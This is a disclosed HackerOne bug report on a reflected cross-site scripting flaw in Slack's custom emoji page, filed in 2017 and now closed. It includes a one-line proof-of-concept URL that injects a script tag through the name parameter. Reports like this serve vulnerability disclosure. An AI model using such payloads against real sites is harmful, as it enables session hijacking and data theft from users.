---
title: "The Custom Emoji Page has a Reflected XSS"
type: raw-vuln-report
source: hackerone
program: slack
platform_id: "258198"
url: https://hackerone.com/reports/258198
severity: high
state: closed
published: 2017-09-24
submitted: 2017-08-09
fetched_at: 2026-11-04
immutable: true
---

# The Custom Emoji Page has a Reflected XSS

## Report Details
- **Report ID**: 258198
- **URL**: https://hackerone.com/reports/258198
- **State**: Closed
- **Severity**: high
- **Submitted**: 2017-08-09T09:03:33.645Z
- **Disclosed**: 2017-09-24T06:40:12.327Z

## Reporter
- **Username**: co3k
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: slack

## Vulnerability Information
The Custom Emoji Page has a Reflected XSS in building flash message.

The following is the PoC.
https://{team}.slack.com/customize/emoji?added=1&name=vuln"><script>alert(0);<%2Fscript>

## Attachments
No attachments
